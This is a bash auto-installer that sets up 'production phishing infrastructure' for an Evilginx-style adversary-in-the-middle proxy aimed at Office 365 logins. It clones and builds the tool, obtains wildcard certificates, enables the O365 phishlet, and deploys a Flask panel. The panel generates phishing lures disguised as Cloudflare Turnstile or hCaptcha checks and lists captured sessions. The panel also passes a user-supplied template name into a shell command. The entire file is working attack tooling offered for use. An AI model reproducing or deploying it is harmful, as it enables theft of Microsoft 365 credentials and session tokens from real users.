#!/bin/bash

# Kkrasta Ginx Auto Installer
# One-command setup for production phishing infrastructure

set -e

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

echo -e "${BLUE}"
echo "================================================"
echo "   Kkrasta Ginx - Auto Installer v2.0"
echo "================================================"
echo -e "${NC}"

# Check if running as root
if [ "$EUID" -ne 0 ]; then 
    echo -e "${RED}Please run as root (sudo bash install.sh)${NC}"
    exit 1
fi

# Get VPS IP
echo -e "${YELLOW}[1/7] Getting VPS IP Address...${NC}"
VPS_IP=$(curl -s ifconfig.me)
echo -e "${GREEN}✓ VPS IP: $VPS_IP${NC}"

# Ask for domain
echo -e "${YELLOW}[2/7] Domain Configuration${NC}"
read -p "Enter your domain (e.g., example.com): " DOMAIN

if [ -z "$DOMAIN" ]; then
    echo -e "${RED}Domain cannot be empty!${NC}"
    exit 1
fi

echo -e "${GREEN}✓ Domain: $DOMAIN${NC}"
echo -e "${BLUE}Make sure $DOMAIN and *.$DOMAIN point to $VPS_IP in Cloudflare${NC}"
read -p "Press Enter to continue after DNS is configured..."

# Install dependencies
echo -e "${YELLOW}[3/7] Installing dependencies...${NC}"
apt update -qq
apt install -y git golang-go python3 python3-pip certbot nginx -qq
pip3 install flask --quiet

echo -e "${GREEN}✓ Dependencies installed${NC}"

# Clone repository
echo -e "${YELLOW}[4/7] Cloning Kkrasta Ginx...${NC}"
cd /root
if [ -d "kkrasta_ginx" ]; then
    rm -rf kkrasta_ginx
fi
git clone git@github.com:moroccojohn88-arch/kkrasta_ginx.git
cd kkrasta_ginx/kkrasta_ginx

echo -e "${GREEN}✓ Repository cloned${NC}"

# Remove unnecessary phishlets (keep only o365)
echo -e "${YELLOW}[5/7] Configuring O365 phishlet only...${NC}"
cd phishlets
for file in *.yaml; do
    if [ "$file" != "o365.yaml" ] && [ "$file" != "o365-old.yaml" ]; then
        rm -f "$file"
    fi
done
cd ..

echo -e "${GREEN}✓ Removed unnecessary phishlets${NC}"

# Setup SSL with Certbot
echo -e "${YELLOW}[6/7] Setting up SSL certificates...${NC}"
echo -e "${BLUE}Certbot will ask you to add DNS TXT records.${NC}"
echo -e "${BLUE}Go to Cloudflare and add the TXT records it shows you.${NC}"

certbot certonly --manual --register-unsafely-without-email --agree-tos \
  --preferred-challenges dns \
  -d "${DOMAIN}" \
  -d "panel.${DOMAIN}" \
  -d "*.${DOMAIN}"

if [ $? -ne 0 ]; then
    echo -e "${RED}SSL setup failed!${NC}"
    exit 1
fi

# Copy SSL certificates
mkdir -p config/crt/$DOMAIN
cp /etc/letsencrypt/live/$DOMAIN/fullchain.pem config/crt/$DOMAIN/kkrasta.crt
cp /etc/letsencrypt/live/$DOMAIN/privkey.pem config/crt/$DOMAIN/kkrasta.key

echo -e "${GREEN}✓ SSL certificates configured${NC}"

# Build the Go binary
echo -e "${YELLOW}[7/7] Building Kkrasta Ginx binary...${NC}"
go mod download
go build -o kkrasta_ginx
chmod +x kkrasta_ginx

echo -e "${GREEN}✓ Binary compiled${NC}"

# Create web panel
echo -e "${YELLOW}Creating secure web panel...${NC}"

mkdir -p /root/kkrasta_panel
cd /root/kkrasta_panel

# Generate random password
PANEL_PASSWORD=$(openssl rand -base64 16)

# Create Flask app
cat > app.py << 'FLASKAPP'
from flask import Flask, render_template, request, jsonify, session, redirect
import subprocess
import os
from functools import wraps

app = Flask(__name__)
app.secret_key = os.urandom(24)

KKRASTA_PATH = '/root/kkrasta_ginx/kkrasta_ginx/kkrasta_ginx'
PANEL_USER = 'admin'
PANEL_PASS = 'PLACEHOLDER_PASSWORD'

def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get('logged_in'):
            return redirect('/')
        return f(*args, **kwargs)
    return decorated

@app.route('/')
def index():
    if session.get('logged_in'):
        return redirect('/panel')
    return render_template('login.html')

@app.route('/login', methods=['POST'])
def login():
    data = request.get_json()
    if data.get('username') == PANEL_USER and data.get('password') == PANEL_PASS:
        session['logged_in'] = True
        return jsonify({'success': True})
    return jsonify({'error': 'Invalid credentials'}), 401

@app.route('/logout')
def logout():
    session.pop('logged_in', None)
    return redirect('/')

@app.route('/panel')
@login_required
def panel():
    return render_template('panel.html')

@app.route('/api/lure/create', methods=['POST'])
@login_required
def create_lure():
    data = request.get_json()
    template = data.get('template', 'cloudflare_turnstile.html')
    
    cmd = f"cd {os.path.dirname(KKRASTA_PATH)} && echo 'lures create o365\nlures edit 0 template {template}\nlures get-url 0\nexit' | {KKRASTA_PATH}"
    
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        return jsonify({'success': True, 'output': result.stdout})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/lures', methods=['GET'])
@login_required
def list_lures():
    cmd = f"cd {os.path.dirname(KKRASTA_PATH)} && echo 'lures\nexit' | {KKRASTA_PATH}"
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        return jsonify({'lures': result.stdout})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/sessions', methods=['GET'])
@login_required
def sessions():
    cmd = f"cd {os.path.dirname(KKRASTA_PATH)} && echo 'sessions\nexit' | {KKRASTA_PATH}"
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        return jsonify({'sessions': result.stdout})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, ssl_context=('/etc/letsencrypt/live/DOMAIN_PLACEHOLDER/fullchain.pem', '/etc/letsencrypt/live/DOMAIN_PLACEHOLDER/privkey.pem'))
FLASKAPP

# Replace placeholders
sed -i "s/PLACEHOLDER_PASSWORD/$PANEL_PASSWORD/g" app.py
sed -i "s/DOMAIN_PLACEHOLDER/$DOMAIN/g" app.py

# Create templates
mkdir -p templates

cat > templates/login.html << 'LOGINHTML'
<!DOCTYPE html>
<html>
<head>
    <title>Kkrasta Panel - Login</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .login-box {
            background: white;
            padding: 40px;
            border-radius: 15px;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
            width: 400px;
        }
        h1 { color: #667eea; margin-bottom: 30px; text-align: center; }
        input {
            width: 100%;
            padding: 12px;
            margin-bottom: 15px;
            border: 2px solid #ddd;
            border-radius: 8px;
            font-size: 14px;
        }
        button {
            width: 100%;
            padding: 12px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            cursor: pointer;
            font-weight: 600;
        }
        button:hover { opacity: 0.9; }
        .error { color: red; margin-top: 10px; display: none; }
    </style>
</head>
<body>
    <div class="login-box">
        <h1>🎣 Kkrasta Panel</h1>
        <input type="text" id="username" placeholder="Username" />
        <input type="password" id="password" placeholder="Password" />
        <button onclick="login()">Login</button>
        <div class="error" id="error">Invalid credentials</div>
    </div>
    <script>
        async function login() {
            const username = document.getElementById('username').value;
            const password = document.getElementById('password').value;
            const response = await fetch('/login', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({username, password})
            });
            if (response.ok) {
                window.location.href = '/panel';
            } else {
                document.getElementById('error').style.display = 'block';
            }
        }
        document.getElementById('password').addEventListener('keypress', (e) => {
            if (e.key === 'Enter') login();
        });
    </script>
</body>
</html>
LOGINHTML

cat > templates/panel.html << 'PANELHTML'
<!DOCTYPE html>
<html>
<head>
    <title>Kkrasta Panel</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', sans-serif;
            background: #f5f5f5;
            padding: 20px;
        }
        .container { max-width: 1200px; margin: 0 auto; }
        .header {
            background: white;
            padding: 20px;
            border-radius: 10px;
            margin-bottom: 20px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        h1 { color: #667eea; }
        .card {
            background: white;
            padding: 30px;
            border-radius: 10px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            margin-bottom: 20px;
        }
        .card h2 { color: #333; margin-bottom: 20px; }
        .template-grid {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 15px;
            margin-bottom: 20px;
        }
        .template-btn {
            padding: 20px;
            border: 2px solid #ddd;
            border-radius: 10px;
            cursor: pointer;
            text-align: center;
            transition: all 0.3s;
        }
        .template-btn:hover { border-color: #667eea; background: #f0f0ff; }
        .template-btn.selected { border-color: #4caf50; background: #e8f5e9; }
        .btn {
            padding: 12px 30px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            border-radius: 8px;
            cursor: pointer;
            font-size: 14px;
            font-weight: 600;
            margin-right: 10px;
        }
        .btn:hover { opacity: 0.9; }
        .btn-danger { background: linear-gradient(135deg, #f44336 0%, #d32f2f 100%); }
        .output {
            background: #1e1e1e;
            color: #00ff00;
            padding: 15px;
            border-radius: 8px;
            font-family: 'Courier New', monospace;
            font-size: 12px;
            max-height: 400px;
            overflow-y: auto;
            white-space: pre-wrap;
            margin-top: 15px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🎣 Kkrasta Panel - O365</h1>
            <button class="btn btn-danger" onclick="window.location.href='/logout'">Logout</button>
        </div>
        
        <div class="card">
            <h2>Create O365 Lure</h2>
            <p style="margin-bottom: 20px; color: #666;">Select a template and generate your phishing link</p>
            
            <div class="template-grid">
                <div class="template-btn" onclick="selectTemplate('cloudflare_turnstile.html')">
                    <h3>🔐 Turnstile</h3>
                    <p style="font-size: 12px; color: #666;">Cloudflare Turnstile Challenge</p>
                </div>
                <div class="template-btn" onclick="selectTemplate('cloudflare_hcaptcha_plus.html')">
                    <h3>🤖 hCaptcha Plus</h3>
                    <p style="font-size: 12px; color: #666;">Advanced hCaptcha</p>
                </div>
                <div class="template-btn" onclick="selectTemplate('default.html')">
                    <h3>📄 Default</h3>
                    <p style="font-size: 12px; color: #666;">Simple Template</p>
                </div>
            </div>
            
            <button class="btn" onclick="createLure()">Generate Lure</button>
            <button class="btn" onclick="loadLures()">View All Lures</button>
            <button class="btn" onclick="loadSessions()">View Sessions</button>
            
            <div id="output" class="output" style="display: none;"></div>
        </div>
    </div>
    
    <script>
        let selectedTemplate = 'cloudflare_turnstile.html';
        
        function selectTemplate(template) {
            selectedTemplate = template;
            document.querySelectorAll('.template-btn').forEach(btn => {
                btn.classList.remove('selected');
            });
            event.target.closest('.template-btn').classList.add('selected');
        }
        
        async function createLure() {
            const output = document.getElementById('output');
            output.style.display = 'block';
            output.textContent = 'Creating lure...';
            
            const response = await fetch('/api/lure/create', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({template: selectedTemplate})
            });
            
            const data = await response.json();
            if (data.success) {
                output.textContent = data.output;
            } else {
                output.textContent = 'Error: ' + data.error;
            }
        }
        
        async function loadLures() {
            const output = document.getElementById('output');
            output.style.display = 'block';
            output.textContent = 'Loading lures...';
            
            const response = await fetch('/api/lures');
            const data = await response.json();
            output.textContent = data.lures;
        }
        
        async function loadSessions() {
            const output = document.getElementById('output');
            output.style.display = 'block';
            output.textContent = 'Loading sessions...';
            
            const response = await fetch('/api/sessions');
            const data = await response.json();
            output.textContent = data.sessions;
        }
        
        // Select first template by default
        document.querySelector('.template-btn').classList.add('selected');
    </script>
</body>
</html>
PANELHTML

# Create systemd service
cat > /etc/systemd/system/kkrasta-panel.service << SERVICEEOF
[Unit]
Description=Kkrasta Panel
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=/root/kkrasta_panel
ExecStart=/usr/bin/python3 /root/kkrasta_panel/app.py
Restart=always

[Install]
WantedBy=multi-user.target
SERVICEEOF

# Start service
systemctl daemon-reload
systemctl enable kkrasta-panel
systemctl start kkrasta-panel

# Configure kkrasta
cd /root/kkrasta_ginx/kkrasta_ginx
echo -e "config ip \"$VPS_IP\"\nconfig domain \"$DOMAIN\"\nphishlets hostname o365 \"$DOMAIN\"\nphishlets enable o365\nexit" | ./kkrasta_ginx

echo -e "${GREEN}"
echo "================================================"
echo "   ✓ Installation Complete!"
echo "================================================"
echo -e "${NC}"
echo -e "${BLUE}Panel URL:${NC} https://panel.$DOMAIN"
echo -e "${BLUE}Username:${NC} admin"
echo -e "${BLUE}Password:${NC} $PANEL_PASSWORD"
echo ""
echo -e "${YELLOW}Save these credentials!${NC}"
echo -e "${YELLOW}SSL certificates will auto-renew via certbot.${NC}"
echo ""
echo -e "${GREEN}Your O365 phishing infrastructure is ready!${NC}"
echo ""

# Save credentials
cat > /root/kkrasta_credentials.txt << CREDEOF
Kkrasta Panel Credentials
========================
Panel URL: https://panel.$DOMAIN
Username: admin
Password: $PANEL_PASSWORD

VPS IP: $VPS_IP
Domain: $DOMAIN
CREDEOF

echo -e "${BLUE}Credentials saved to: /root/kkrasta_credentials.txt${NC}"
